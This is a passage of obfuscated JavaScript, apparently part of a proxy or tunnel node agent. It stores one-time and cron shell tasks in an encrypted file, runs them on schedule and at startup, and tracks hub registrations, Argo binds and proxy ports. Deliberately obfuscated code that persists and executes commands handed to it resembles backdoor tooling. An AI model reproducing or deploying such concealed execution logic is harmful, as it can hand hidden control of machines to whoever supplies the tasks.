                'HdxSd': gY(0xc23)
            }, d = a0k[gY(0x28f)](0xc), f = a0k[gY(0x3de)](c[gY(0x4ea)], a, d), g = Buffer[gY(0x10da)]([
                f[gY(0xb10)](Buffer['from'](b, c[gY(0x654)])),
                f[gY(0xc02)]()
            ]), h = {
                'nonce': d[gY(0x1165)](c['HdxSd']),
                'tag': f[gY(0x5c3)]()[gY(0x1165)](c[gY(0x1d0)]),
                'ciphertext': g[gY(0x1165)](gY(0xc23))
            };
        return Buffer[gY(0x877)](JSON['stringify'](h), c[gY(0x654)])[gY(0x1165)](gY(0xc23));
    }
    static [a0dc(0x2c4)](a, b) {
        const gZ = a0dc, c = {
                'gcDwb': gZ(0xc23),
                'yZscv': gZ(0xb6e),
                'Gigkl': gZ(0xe5b),
                'HRlQt': gZ(0xe27)
            }, d = JSON[gZ(0x29e)](Buffer['from'](b, c[gZ(0x83f)])['toString'](gZ(0xe27)));
        if (!d[gZ(0x8b2)] || !d[gZ(0xc92)] || !d['ciphertext'])
            throw new Error(c[gZ(0xc7c)]);
        const f = a0k[gZ(0x987)](c[gZ(0x30e)], a, Buffer[gZ(0x877)](d[gZ(0x8b2)], c['gcDwb']));
        return f[gZ(0x1d3)](Buffer[gZ(0x877)](d[gZ(0xc92)], c[gZ(0x83f)])), Buffer[gZ(0x10da)]([
            f[gZ(0xb10)](Buffer[gZ(0x877)](d[gZ(0x18c)], c['gcDwb'])),
            f[gZ(0xc02)]()
        ])[gZ(0x1165)](c['HRlQt']);
    }
    static [a0dc(0x779)]() {
        const h0 = a0dc, a = {
                'TsAZs': function (c, d) {
                    return c === d;
                },
                'Biasm': 'string',
                'mrWiD': 'utf8',
                'ZASlM': function (c, d) {
                    return c !== d;
                },
                'VSDLY': h0(0xb20),
                'kKwln': function (c, d, f) {
                    return c(d, f);
                },
                'qoePb': function (c, d) {
                    return c(d);
                },
                'YRvlC': function (c, d) {
                    return c(d);
                }
            }, b = a0aZ[h0(0x25c)];
        b[h0(0x232)] = [], b[h0(0xdca)] = {
            'hub': [],
            'local': []
        }, b[h0(0x323)] = [];
        if (!b['enabled'])
            return {
                'onetasks': [],
                'crontasks': {}
            };
        try {
            if (!a0l[h0(0xe5d)](b[h0(0xd60)]))
                return {
                    'onetasks': [],
                    'crontasks': {}
                };
            const c = a0l[h0(0x1023)](b[h0(0xd60)], a[h0(0x364)])[h0(0xa4d)]();
            if (!c)
                return {
                    'onetasks': [],
                    'crontasks': {}
                };
            let d;
            try {
                d = JSON[h0(0x29e)](a0aZ[h0(0x2c4)](b[h0(0x1164)], c));
            } catch (l) {
                throw new Error('解密失败\x20(密钥错误或数据被篡改):\x20'[h0(0x10da)](l[h0(0x163)]));
            }
            if (!d || a[h0(0xe0)](d['magic'], a0aZ[h0(0x222)]))
                throw new Error(a['VSDLY']);
            const f = a['kKwln'](parseInt, d[h0(0x315)], 0xa) || 0x0;
            if (f > a0aZ[h0(0x305)])
                return b[h0(0x1006)] = !![], a0S[h0(0x384)](h0(0x870)['concat'](f, '\x20高于支持版本\x20')['concat'](a0aZ[h0(0x305)], h0(0xdd5))), {
                    'onetasks': [],
                    'crontasks': {}
                };
            if (f !== a0aZ['VERSION'])
                throw new Error(h0(0xd05)[h0(0x10da)](f));
            const g = d[h0(0xb72)] || {};
            b[h0(0x10e4)] = d['saved_at'] || null;
            const h = Array[h0(0xb1a)](g[h0(0xda)]) ? g[h0(0xda)]['map'](String) : [], i = {};
            for (const [m, n] of Object['entries'](g[h0(0x708)] || {}))
                i[a['qoePb'](String, m)] = a[h0(0xd3f)](String, n);
            b['hubregs'] = (Array[h0(0xb1a)](g[h0(0x232)]) ? g[h0(0x232)] : [])[h0(0x111e)](o => o && typeof o[h0(0x445)] === h0(0x810) && typeof o[h0(0x9c2)] === 'string')[h0(0xd29)](o => ({
                'hub': o['hub'],
                'kname': o[h0(0x9c2)],
                'ports': Array[h0(0xb1a)](o[h0(0xbdf)]) ? o[h0(0xbdf)]['filter'](q => Number[h0(0xed)](q) && q >= 0x1 && q <= 0xffff) : [],
                'group': String(o['group'] || '')['trim']()['toLowerCase']()
            }));
            const j = o => (Array[h0(0xb1a)](o) ? o : [])[h0(0x111e)](q => Number[h0(0xed)](q) && q >= 0x1 && q <= 0xffff);
            return g[h0(0xdca)] && !Array[h0(0xb1a)](g[h0(0xdca)]) ? b[h0(0xdca)] = {
                'hub': a[h0(0xd3f)](j, g[h0(0xdca)][h0(0x445)]),
                'local': j(g[h0(0xdca)][h0(0x69e)])
            } : b[h0(0xdca)] = {
                'hub': [],
                'local': a[h0(0x3fa)](j, g[h0(0xdca)])
            }, b[h0(0x323)] = (Array[h0(0xb1a)](g[h0(0x323)]) ? g[h0(0x323)] : [])[h0(0x111e)](o => o && typeof o['name'] === h0(0x810) && o[h0(0xb27)] && Number[h0(0xed)](o[h0(0xcec)]) && o[h0(0xcec)] >= 0x1 && o[h0(0xcec)] <= 0xffff)[h0(0xd29)](o => {
                const h1 = h0, p = {
                        'port': o[h1(0xcec)],
                        'name': o[h1(0xb27)]
                    };
                if (a['TsAZs'](typeof o[h1(0x1164)], a['Biasm']) && o[h1(0x1164)])
                    p[h1(0x1164)] = o[h1(0x1164)];
                return p;
            }), a0S[h0(0xc59)](h0(0x80f)[h0(0x10da)](h[h0(0x77b)], h0(0xc8))['concat'](Object[h0(0xbfb)](i)[h0(0x77b)], h0(0x655))[h0(0x10da)](b[h0(0x232)][h0(0x77b)], ',\x20proxyport(hub)=')['concat'](b[h0(0xdca)]['hub']['length'], h0(0xd89))[h0(0x10da)](b[h0(0xdca)][h0(0x69e)]['length'], h0(0xac0))[h0(0x10da)](b[h0(0x323)][h0(0x77b)])), {
                'onetasks': h,
                'crontasks': i
            };
        } catch (o) {
            return a0aZ['quarantine'](h0(0x532)['concat'](o[h0(0x163)])), {
                'onetasks': [],
                'crontasks': {}
            };
        }
    }
    static [a0dc(0x1f6)]() {
        const h2 = a0dc;
        return [...a0aZ[h2(0x25c)][h2(0x232)] || []];
    }
    static ['saveHubregs'](a) {
        const h3 = a0dc, b = a0aZ[h3(0x25c)];
        if (!b[h3(0x98)] || b[h3(0x1006)])
            return ![];
        return b[h3(0x232)] = (a || [])[h3(0x111e)](c => c && c[h3(0x445)] && c[h3(0x9c2)])[h3(0xd29)](c => ({
            'hub': String(c[h3(0x445)]),
            'kname': String(c[h3(0x9c2)]),
            'ports': (c[h3(0xbdf)] || [])[h3(0x111e)](d => Number[h3(0xed)](d) && d >= 0x1 && d <= 0xffff),
            'group': String(c['group'] || '')[h3(0xa4d)]()[h3(0x9f4)]()
        })), a0aZ['save'](a0aH['onetasks'], a0aH['crontasks']);
    }
    static [a0dc(0x7bb)]() {
        const h4 = a0dc, a = a0aZ[h4(0x25c)][h4(0xdca)] || {};
        return {
            'hub': [...a['hub'] || []],
            'local': [...a[h4(0x69e)] || []]
        };
    }
    static [a0dc(0x56b)](a) {
        const h5 = a0dc, b = {
                'gDBkI': function (f, g) {
                    return f === g;
                },
                'NUvVu': h5(0x371),
                'oKODy': function (f, g) {
                    return f(g);
                },
                'FOjhX': function (f, g) {
                    return f > g;
                },
                'QmvyF': function (f, g) {
                    return f(g);
                }
            }, c = a0aZ[h5(0x25c)];
        if (!c[h5(0x98)] || c[h5(0x1006)])
            return ![];
        const d = f => {
            const h6 = h5, g = new Set();
            for (const h of f || []) {
                if (b[h6(0x610)](typeof h, b[h6(0xc8e)]))
                    continue;
                const i = b[h6(0x31c)](Number, h);
                if (!Number[h6(0xed)](i) || i < 0x1 || b[h6(0x125)](i, 0xffff))
                    continue;
                g[h6(0x433)](i);
            }
            return [...g][h6(0xc7d)]((j, k) => j - k);
        };
        return c[h5(0xdca)] = a && !Array[h5(0xb1a)](a) ? {
            'hub': b[h5(0x31c)](d, a[h5(0x445)]),
            'local': d(a[h5(0x69e)])
        } : {
            'hub': [],
            'local': b[h5(0x7a9)](d, a)
        }, a0aZ[h5(0x1109)](a0aH[h5(0xda)], a0aH[h5(0x708)]);
    }
    static [a0dc(0x486)]() {
        const h7 = a0dc;
        return (a0aZ[h7(0x25c)][h7(0x323)] || [])[h7(0xd29)](a => ({ ...a }));
    }
    static ['saveArgobinds'](a) {
        const h8 = a0dc, b = {
                'SlkWH': function (d, f) {
                    return d(f);
                },
                'PAplW': h8(0x810),
                'trKXf': function (d, f) {
                    return d(f);
                }
            }, c = a0aZ[h8(0x25c)];
        if (!c['enabled'] || c[h8(0x1006)])
            return ![];
        return c[h8(0x323)] = (a || [])[h8(0x111e)](d => d && d['name'] && Number[h8(0xed)](d[h8(0xcec)]) && d[h8(0xcec)] >= 0x1 && d[h8(0xcec)] <= 0xffff)[h8(0xd29)](d => {
            const h9 = h8, f = {
                    'port': d[h9(0xcec)],
                    'name': b[h9(0xa27)](String, d['name'])
                };
            if (typeof d[h9(0x1164)] === b[h9(0x201)] && d[h9(0x1164)])
                f[h9(0x1164)] = b[h9(0x4fe)](String, d[h9(0x1164)]);
            return f;
        }), a0aZ[h8(0x1109)](a0aH['onetasks'], a0aH['crontasks']);
    }
    static [a0dc(0x195)](a) {
        const ha = a0dc;
        try {
            const b = a0aZ[ha(0x25c)];
            if (b[ha(0xd60)] && a0l[ha(0xe5d)](b[ha(0xd60)])) {
                const c = ''['concat'](b[ha(0xd60)], ha(0xf97))['concat'](Date['now']());
                a0l[ha(0x9ff)](b[ha(0xd60)], c), a0S['error']('[TaskStore]\x20❌\x20'['concat'](a, ha(0x667))[ha(0x10da)](c));
            } else
                a0S[ha(0x384)](ha(0xbf4)[ha(0x10da)](a));
        } catch (d) {
            a0S['error'](ha(0xbf4)[ha(0x10da)](a, ha(0xf95))[ha(0x10da)](d[ha(0x163)]));
        }
    }
    static [a0dc(0x1109)](a, b) {
        const hb = a0dc, c = a0aZ[hb(0x25c)];
        if (!c[hb(0x98)] || c['locked'])
            return ![];
        let d = null;
        try {
            const f = {
                    'magic': a0aZ['MAGIC'],
                    'version': a0aZ[hb(0x305)],
                    'saved_at': new Date()[hb(0x82f)]()[hb(0xe3b)](/\.\d+Z$/, 'Z'),
                    'data': {
                        'onetasks': a || [],
                        'crontasks': b || {},
                        'hubregs': c['hubregs'] || [],
                        'argobinds': c['argobinds'] || [],
                        'proxyports': c['proxyports'] || {
                            'hub': [],
                            'local': []
                        }
                    }
                }, g = a0aZ[hb(0xc89)](c[hb(0x1164)], JSON[hb(0xe5f)](f));
            return a0l[hb(0x809)](a0o['dirname'](c[hb(0xd60)]), { 'recursive': !![] }), d = ''['concat'](c['path'], hb(0x9d))[hb(0x10da)](process[hb(0xf9d)]), a0l[hb(0x2ad)](d, g, hb(0xe27)), a0l['renameSync'](d, c['path']), c[hb(0x10e4)] = f['saved_at'], !![];
        } catch (h) {
            a0S['error']('[TaskStore]\x20❌\x20保存失败\x20(内存任务不受影响):\x20'[hb(0x10da)](h[hb(0x163)]));
            try {
                if (d && a0l[hb(0xe5d)](d))
                    a0l['unlinkSync'](d);
            } catch (i) {
            }
            return ![];
        }
    }
}
class a0b0 {
    static ['cronJobs'] = new Map();
    static [a0dc(0x8ef)] = ![];
    static [a0dc(0x166)] = [];
    static [a0dc(0x98f)] = ![];
    static ['_withOnetimeLock'](a) {
        const b = {
            'bozLR': function (c, d) {
                return c(d);
            },
            'LcXnK': function (c) {
                return c();
            },
            'tHIqA': function (c, d) {
                return c(d);
            },
            'yuOLB': function (c) {
                return c();
            }
        };
        return new Promise((c, d) => {
            const hh = a0b, f = () => {
                    const he = a0b, g = {
                            'STtlF': function (i, j) {
                                const hc = a0b;
                                return b[hc(0x5ba)](i, j);
                            },
                            'ffsmr': function (i, j) {
                                const hd = a0b;
                                return b[hd(0x5ba)](i, j);
                            }
                        };
                    a0b0[he(0x8ef)] = !![];
                    let h;
                    try {
                        h = b[he(0x1045)](a);
                    } catch (i) {
                        a0b0[he(0x8ef)] = ![], b['tHIqA'](d, i), a0b0[he(0xb69)]();
                        return;
                    }
                    Promise[he(0x7b6)](h)[he(0x4ca)](j => {
                        const hf = he;
                        a0b0[hf(0x8ef)] = ![], g[hf(0x997)](c, j), a0b0['_drainOnetimeQueue']();
                    }, j => {
                        const hg = he;
                        a0b0['_onetimeLockBusy'] = ![], g['ffsmr'](d, j), a0b0[hg(0xb69)]();
                    });
                };
            !a0b0[hh(0x8ef)] ? b[hh(0xe51)](f) : a0b0[hh(0x166)][hh(0x685)](f);
        });
    }
    static [a0dc(0xb69)]() {
        const hi = a0dc, a = {
                'VmKdC': function (c) {
                    return c();
                }
            };
        if (a0b0['_onetimeLockBusy'])
            return;
        const b = a0b0['_onetimeLockQueue'][hi(0x78d)]();
        if (b)
            a[hi(0xcd3)](b);
    }
    static [a0dc(0x8c)](a, b) {
        const hj = a0dc, c = {
                'WYsyA': function (d, f) {
                    return d > f;
                }
            };
        a[hj(0x685)](b), c[hj(0x107a)](a[hj(0x77b)], a0aH['MAX_TASK_LOG_SIZE']) && a[hj(0xedd)](0x0, a[hj(0x77b)] - a0aH[hj(0x938)]);
    }
    static ['_formatLogEntry'](a, b, c, d, f = null) {
        const hk = a0dc, g = new Date()[hk(0x82f)]();
        return {
            'ts': g,
            'cmd': a,
            'output': b,
            'exitcode': c,
            'type': d,
            'cron': f,
            'formatted': ''['concat'](g, '\x20----\x20')['concat'](a, hk(0x117a))[hk(0x10da)](c, '\x0a')[hk(0x10da)](b?.[hk(0xa4d)]() || '')
        };
    }
    static [a0dc(0x25e)]() {
        const hl = a0dc;
        return {
            'status': 'ok',
            'count': a0aH[hl(0xda)]['length'],
            'tasks': a0aH[hl(0xda)]
        };
    }
    static [a0dc(0xa71)] = /^\s*(?:#|rem\b)\s*kisama-task:\s*(.*)$/i;
    static [a0dc(0x1b3)](a) {
        const hm = a0dc, b = {
                'rXHjH': function (d, f) {
                    return d(f);
                },
                'xgYwp': function (d, f) {
                    return d ?? f;
                }
            }, c = b[hm(0x706)](String, b[hm(0x7d7)](a, ''))[hm(0x136)]('\x0a')['slice'](0x0, 0x3);
        for (const d of c) {
            const f = a0b0[hm(0xa71)][hm(0xa38)](d);
            if (!f)
                continue;
            const g = /\bid=(\d+)\b/[hm(0xa38)](f[0x1])?.[0x1];
            if (!g)
                return null;
            const h = Number(/\bupdated=(\d+)\b/[hm(0xa38)](f[0x1])?.[0x1] || 0x0);
            return {
                'id': g,
                'updated': h
            };
        }
        return null;
    }
    static [a0dc(0xef3)](a) {
        const hn = a0dc, b = {
                'UOcUZ': function (d, f) {
                    return d(f);
                },
                'gUKFW': function (d, f) {
                    return d ?? f;
                },
                'qTkUA': function (d, f) {
                    return d(f);
                }
            }, c = b['UOcUZ'](String, b['gUKFW'](a, ''))[hn(0x136)]('\x0a');
        for (let d = 0x0; d < Math[hn(0x640)](0x3, c[hn(0x77b)]); d++) {
            if (a0b0[hn(0xa71)][hn(0x367)](c[d]))
                return [
                    ...c[hn(0xb3a)](0x0, d),
                    ...c[hn(0xb3a)](d + 0x1)
                ]['join']('\x0a');
        }
        return b[hn(0x7e1)](String, b[hn(0x916)](a, ''));
    }
    static [a0dc(0x45b)](a, b, c) {
        const ho = a0dc, d = {
                'mIRbS': function (j, k) {
                    return j === k;
                },
                'LPHyu': ho(0x462),
                'cZHiz': ho(0x891)
            }, f = a0b0[ho(0xef3)](a), g = d[ho(0x119)](process[ho(0x354)], d[ho(0xc2e)]) ? d[ho(0xe38)] : '#', h = ''[ho(0x10da)](g, '\x20kisama-task:\x20id=')[ho(0x10da)](b, '\x20updated=')['concat'](c), i = f[ho(0x136)]('\x0a');
        return i[ho(0xedd)](i[0x0]?.['startsWith']('#!') ? 0x1 : 0x0, 0x0, h), i[ho(0x801)]('\x0a');
    }
    static [a0dc(0xbe0)](a, b) {
        const hp = a0dc, c = {
                'jubhI': function (j, k) {
                    return j(k);
                },
                'aGEFn': function (j, k) {
                    return j < k;
                },
                'OLPlx': function (j, k) {
                    return j(k);
                },
                'GyHbG': function (j, k) {
                    return j === k;
                }
            }, d = Date[hp(0x50d)](), f = j => (j || [])['map'](k => ({
                'raw': String(k ?? ''),
                'meta': a0b0[hp(0x1b3)](k),
                'eff': a0b0[hp(0xef3)](k)[hp(0xa4d)]()
            })), g = c['jubhI'](f, b), h = new Set(), i = [];
        for (const {
                    raw: j,
                    meta: k,
                    eff: l
                } of c['jubhI'](f, a)) {
            let m = -0x1;
            k && (m = g['findIndex']((p, q) => !h[hp(0x3db)](q) && p['meta'] && p[hp(0x704)]['id'] === k['id']));
            c['aGEFn'](m, 0x0) && (m = g[hp(0xe2d)]((p, q) => !h['has'](q) && p[hp(0x177)] === l && (!k || !p[hp(0x704)])));
            if (m < 0x0) {
                i[hp(0x685)](a0b0[hp(0x45b)](l, c[hp(0xa0b)](String, d), d));
                continue;
            }
            const n = g[m];
            h[hp(0x433)](m);
            if (c[hp(0xb80)](n[hp(0x177)], l)) {
                n['meta'] ? i[hp(0x685)](a0b0['withTaskMeta'](n['raw'], n[hp(0x704)]['id'], n[hp(0x704)][hp(0x10b6)])) : i[hp(0x685)](a0b0['withTaskMeta'](n['raw'], k ? k['id'] : String(d), k && k[hp(0x10b6)] ? k[hp(0x10b6)] : d));
                continue;
            }
            const o = n[hp(0x704)] ? n[hp(0x704)]['id'] : k ? k['id'] : c[hp(0x5a5)](String, d);
            i[hp(0x685)](a0b0[hp(0x45b)](l, o, d));
        }
        return i;
    }
    static [a0dc(0x5e1)](a, b) {
        const hq = a0dc, c = {
                'kbYKz': function (j, k) {
                    return j < k;
                },
                'YVkAc': function (j, k) {
                    return j < k;
                },
                'COCzJ': function (j, k) {
                    return j(k);
                },
                'MFpmj': function (j, k) {
                    return j === k;
                }
            }, d = Date[hq(0x50d)](), f = ([j, k]) => ({
                'expr': String(j),
                'raw': String(k ?? ''),
                'meta': a0b0['parseTaskMeta'](k),
                'eff': a0b0[hq(0xef3)](k)[hq(0xa4d)]()
            }), g = Object['entries'](b || {})[hq(0xd29)](f), h = new Set(), i = {};
        for (const {
                    expr: j,
                    raw: k,
                    meta: l,
                    eff: m
                } of Object['entries'](a || {})['map'](f)) {
            let n = -0x1;
            l && (n = g[hq(0xe2d)]((q, r) => !h['has'](r) && q[hq(0x704)] && q['meta']['id'] === l['id']));
            c[hq(0xecb)](n, 0x0) && (n = g[hq(0xe2d)]((q, r) => !h[hq(0x3db)](r) && q[hq(0x101e)] === j && q['eff'] === m && (!l || !q[hq(0x704)])));
            if (c[hq(0xe49)](n, 0x0)) {
                i[j] = a0b0['withTaskMeta'](m, c[hq(0xcb)](String, d), d);
                continue;
            }
            const o = g[n];
            h[hq(0x433)](n);
            if (c[hq(0xb56)](o[hq(0x177)], m) && c[hq(0xb56)](o[hq(0x101e)], j)) {
                o[hq(0x704)] ? i[j] = a0b0[hq(0x45b)](o[hq(0xe78)], o[hq(0x704)]['id'], o[hq(0x704)][hq(0x10b6)]) : i[j] = a0b0[hq(0x45b)](o[hq(0xe78)], l ? l['id'] : c['COCzJ'](String, d), l && l['updated'] ? l['updated'] : d);
                continue;
            }
            const p = o['meta'] ? o[hq(0x704)]['id'] : l ? l['id'] : String(d);
            i[j] = a0b0[hq(0x45b)](m, p, d);
        }
        return i;
    }
    static ['onetimeTaskKey'](a) {
        const hr = a0dc, b = a0b0[hr(0x1b3)](a);
        return ''[hr(0x10da)](b ? b['id'] : '', '\x00')[hr(0x10da)](a0b0['stripTaskMetaLine'](a)[hr(0xa4d)]());
    }
    static ['onetimeNeedsLaunch'](a, b) {
        const hs = a0dc, c = {
                'MpGDq': function (f, g) {
                    return f + g;
                },
                'AaFFt': function (f, g) {
                    return f <= g;
                },
                'lrdZj': function (f, g) {
                    return f - g;
                }
            }, d = new Map();
        for (const f of a || []) {
            const g = a0b0[hs(0xee7)](f);
            d[hs(0xaca)](g, c[hs(0x9b5)](d[hs(0x951)](g) || 0x0, 0x1));
        }
        for (const h of b || []) {
            const i = a0b0[hs(0xee7)](h), j = d['get'](i) || 0x0;
            if (c[hs(0xa09)](j, 0x0))
                return !![];
            d[hs(0xaca)](i, c[hs(0x109f)](j, 0x1));
        }
        return ![];
    }
    static async [a0dc(0xa8c)](a) {
        const ht = a0dc, b = { 'YDojw': ht(0xefc) }, c = [];
        a0b0[ht(0x98f)] = !![];
        try {
            for (const d of a || []) {
                const f = await a0aT[ht(0x3f7)](d), g = a0b0[ht(0x10b5)](d, f['result'], f[ht(0xba4)], b[ht(0x54f)]);
                a0b0[ht(0x8c)](a0aH[ht(0x16c)], g), c[ht(0x685)]({
                    'cmd': d,
                    'exitcode': f[ht(0xba4)],
                    'output': f['result'],
                    'timeout': f[ht(0x580)]
                });
            }
        } finally {
            a0b0[ht(0x98f)] = ![];
        }
        return c;
    }
    static async ['setOnetimeTasks'](a) {
        const hu = a0dc, b = {
                'FlNpI': function (c, d) {
                    return c > d;
                }
            };
        if (!Array[hu(0xb1a)](a)) {
            const c = new Error(hu(0xf7));
            c[hu(0xe84)] = 0x190;
            throw c;
        }
        return a0b0[hu(0xdb0)](async () => {
            const hv = hu, d = [...a0aH[hv(0xda)]], f = b[hv(0x2c2)](a['length'], 0x0) ? a0b0['normalizeOnetimeTasks'](a, d) : [], g = b[hv(0x2c2)](f[hv(0x77b)], 0x0) && a0b0['onetimeNeedsLaunch'](d, f);
            a0aH[hv(0xda)] = f;
            const h = a0aZ[hv(0x1109)](a0aH[hv(0xda)], a0aH[hv(0x708)]);
            let i = [];
            g && (i = await a0b0[hv(0xa8c)]([...f]));
            const j = i[hv(0xd29)]((k, l) => ({
                'index': l,
                'cmd': k[hv(0xb60)],
                'exitcode': k[hv(0xba4)],
                'output': k[hv(0x776)],
                'status': k['exitcode'] === 0x0 ? 'ok' : 'error'
            }));
            return {
                'status': 'ok',
                'count': a0aH[hv(0xda)][hv(0x77b)],
                'tasks': a0aH[hv(0xda)],
                'executed': j,
                'persisted': h
            };
        });
    }
    static [a0dc(0x770)]() {
        const hw = a0dc;
        return {
            'status': 'ok',
            'count': Object[hw(0xbfb)](a0aH[hw(0x708)])[hw(0x77b)],
            'tasks': a0aH['crontasks']
        };
    }
    static [a0dc(0x9f7)](a) {
        const hx = a0dc, b = {
                'ohViT': 'function',
                'pRCsM': function (d, f) {
                    return d === f;
                },
                'DBtjA': 'cron',
                'oyTPS': hx(0x384),
                'hfCFF': function (d, f) {
                    return d - f;
                },
                'GQKZN': function (d, f) {
                    return d > f;
                }
            };
        this[hx(0x750)][hx(0xcce)](d => {
            const hy = hx;
            typeof d[hy(0xc46)] === b[hy(0x248)] && d['stop'](), b[hy(0xa07)](typeof d[hy(0x1df)], b[hy(0x248)]) && d[hy(0x1df)]();
        }), this['cronJobs'][hx(0xc36)]();
        const c = [];
        for (const d of Object['keys'](a || {})) {
            !a0t['validate'](d) && c[hx(0x685)](d);
        }
        if (c[hx(0x77b)] > 0x0)
            return {
                'status': b['oyTPS'],
                'message': hx(0x73f)['concat'](c[hx(0x801)](',\x20')),
                'valid_count': b[hx(0x488)](Object[hx(0xbfb)](a || {})[hx(0x77b)], c['length'])
            };
        a0aH[hx(0x708)] = a && b[hx(0x3fe)](Object[hx(0xbfb)](a)[hx(0x77b)], 0x0) ? a0b0['normalizeCronTasks'](a, a0aH[hx(0x708)]) : {};
        for (const [f, g] of Object[hx(0x82e)](a0aH[hx(0x708)])) {
            const h = a0t[hx(0x47e)](f, async () => {
                const hz = hx, i = await a0aT[hz(0x3f7)](g), j = this[hz(0x10b5)](g, i[hz(0x43d)], i[hz(0xba4)], b['DBtjA'], f);
                this[hz(0x8c)](a0aH[hz(0x495)], j);
            });
            this[hx(0x750)]['set'](f, h);
        }
        return a0aH[hx(0xb01)] = b[hx(0x3fe)](Object['keys'](a0aH[hx(0x708)])[hx(0x77b)], 0x0), {
            'status': 'ok',
            'count': Object['keys'](a0aH[hx(0x708)])['length'],
            'tasks': a0aH[hx(0x708)],
            'persisted': a0aZ[hx(0x1109)](a0aH['onetasks'], a0aH[hx(0x708)])
        };
    }
    static [a0dc(0x41c)]() {
        const hA = a0dc;
        return {
            'onetime': {
                'pending': a0b0[hA(0x98f)],
                'count': a0aH[hA(0xda)]['length']
            },
            'cron': {
                'active': a0aH[hA(0xb01)],
                'count': Object['keys'](a0aH[hA(0x708)])[hA(0x77b)],
                'check_interval': a0aH[hA(0x75d)]
            },
            'persistence': {
                'enabled': a0aZ['state']['enabled'],
                'store_path': a0aZ[hA(0x25c)][hA(0xd60)],
                'last_saved_at': a0aZ[hA(0x25c)][hA(0x10e4)]
            }
        };
    }
    static ['getOnetimeLogs'](a = 0x32) {
        const hB = a0dc, b = a0aH[hB(0x16c)][hB(0xb3a)](-a);
        return {
            'status': 'ok',
            'count': b[hB(0x77b)],
            'logs': b
        };
    }
    static [a0dc(0x8a6)](a = 0x32) {
        const hC = a0dc, b = a0aH[hC(0x495)][hC(0xb3a)](-a);
        return {
            'status': 'ok',
            'count': b['length'],
            'logs': b
        };
    }
    static [a0dc(0x245)]() {
        const hD = a0dc, a = a0aH['onetimetasks_log']['length'];
        return a0aH[hD(0x16c)] = [], {
            'status': 'ok',
            'cleared': hD(0xefc)
        };
    }
    static [a0dc(0x736)]() {
        const hE = a0dc, a = a0aH['crontasks_log']['length'];
        return a0aH[hE(0x495)] = [], {
            'status': 'ok',
            'cleared': hE(0xb83)
        };
    }
    static [a0dc(0x465)]() {
        const hF = a0dc, a = {
                'apyuH': function (g, h) {
                    return g - h;
                },
                'pOxNg': function (g, h) {
                    return g - h;
                }
            }, b = a0aH[hF(0x16c)][hF(0x111e)](g => g['exitcode'] === 0x0)[hF(0x77b)], c = a['apyuH'](a0aH[hF(0x16c)][hF(0x77b)], b), d = a0aH[hF(0x495)][hF(0x111e)](g => g[hF(0xba4)] === 0x0)[hF(0x77b)], f = a[hF(0xe98)](a0aH[hF(0x495)][hF(0x77b)], d);
        return {
            'onetime': {
                'total_logged': a0aH[hF(0x16c)]['length'],
                'max_capacity': a0aH[hF(0x938)],
                'recent_success': b,
                'recent_failed': c
            },
            'cron': {
                'total_logged': a0aH['crontasks_log'][hF(0x77b)],
                'max_capacity': a0aH[hF(0x938)],
                'recent_success': d,
                'recent_failed': f
            }
        };
    }
    static async [a0dc(0x262)]() {
        const a = {
            'eHied': function (b, c) {
                return b === c;
            }
        };
        return a0b0['_withOnetimeLock'](async () => {
            const hG = a0b, b = [...a0aH[hG(0xda)]];
            if (a[hG(0x97)](b[hG(0x77b)], 0x0))
                return {
                    'status': 'ok',
                    'executed': 0x0,
                    'results': []
                };
            const c = await a0b0[hG(0xa8c)](b);
            return {
                'status': 'ok',
                'executed': c['length'],
                'results': c
            };
        });
    }
    static [a0dc(0x538)]() {
        const hH = a0dc, a = {
                'Umfzh': function (c, d) {
                    return c > d;
                }
            };
        a0aZ['init']();
        const b = a0aZ[hH(0x779)]();
        b[hH(0xda)][hH(0x77b)] > 0x0 && (a0aH['onetasks'] = b['onetasks']);
        if (a[hH(0xf7f)](Object[hH(0xbfb)](b['crontasks'])[hH(0x77b)], 0x0))
            try {
                a0b0[hH(0x9f7)](b[hH(0x708)]);
            } catch (c) {
                a0S[hH(0x384)](hH(0xfb4)[hH(0x10da)](c[hH(0x163)]));
            }
        a[hH(0xf7f)](a0aH['onetasks'][hH(0x77b)], 0x0) && a0b0[hH(0x262)]()[hH(0x3e6)](d => a0S[hH(0x384)]('[TaskStore]\x20❌\x20启动任务恢复执行异常\x20(不影响服务):\x20'[hH(0x10da)](d[hH(0x163)])));
    }
}
const a0b1 = a0dc(0x217), a0b2 = ((() => {
        const hI = a0dc, a = {
                'mFtqC': function (c, d) {
                    return c(d);
                },
                'lnrdY': function (c, d) {
                    return c > d;
                },
                'kTyFn': hI(0x316)
            }, b = a[hI(0x570)](String, process.env.KISAMA_EDGE_HOSTS || '')['split'](',')[hI(0xd29)](c => c[hI(0xa4d)]())[hI(0x111e)](Boolean);
        return a[hI(0xf72)](b['length'], 0x0) ? b : [
            a[hI(0xc69)],
            hI(0xeca)
        ];
    })()), a0b3 = 0x1ea4, a0b4 = a0dc(0xcc7), a0b5 = a0dc(0x9bf), a0b6 = 0x4000, a0b7 = [
        [
            a0dc(0x105d),
            ''
        ],
        [
            a0dc(0x1a2),
            a0dc(0x9ae)
        ],
        [
            a0dc(0x1a2),
            'POST'
        ],
        [
            a0dc(0xce8),
            '/'
        ],
        [
            ':path',
            a0dc(0x1078)
        ],
        [
            a0dc(0x88f),
            a0dc(0x79b)
        ],
        [
            a0dc(0x88f),
            a0dc(0xdfd)
        ],
        [
            a0dc(0x458),
            a0dc(0x35c)
        ],
        [
            a0dc(0x458),
            '204'
        ],
        [
            a0dc(0x458),
            a0dc(0xbdb)
        ],
        [
            a0dc(0x458),
            a0dc(0xe73)
        ],
        [
            a0dc(0x458),
            '400'
        ],
        [
            ':status',
            a0dc(0xb0e)
        ],
        [
            a0dc(0x458),
            '500'
        ],
        [
            a0dc(0xac9),
            ''
        ],
        [
            a0dc(0xb77),
            a0dc(0x2c6)
        ],
        [
            a0dc(0x67b),
            ''
        ],
        [
            a0dc(0xd7b),
            ''
        ],
        [
            'accept',
            ''
        ],
        [
            a0dc(0x36f),
            ''
        ],
        [
            a0dc(0x230),
            ''
        ],
        [
            'allow',
            ''
        ],
        [
            a0dc(0x10ea),
            ''
        ],
        [
            a0dc(0x1004),
            ''
        ],
        [
            a0dc(0x55f),
            ''
        ],
        [
            a0dc(0x204),
            ''
        ],
        [
            a0dc(0x1148),
            ''
        ],
        [
            a0dc(0xceb),
            ''
        ],
        [
            a0dc(0xbf5),
            ''
        ],
        [
            a0dc(0xd03),
            ''
        ],
        [
            a0dc(0x769),
            ''
        ],
        [
            a0dc(0x56d),
            ''
        ],
        [
            a0dc(0x22d),
            ''
        ],
        [
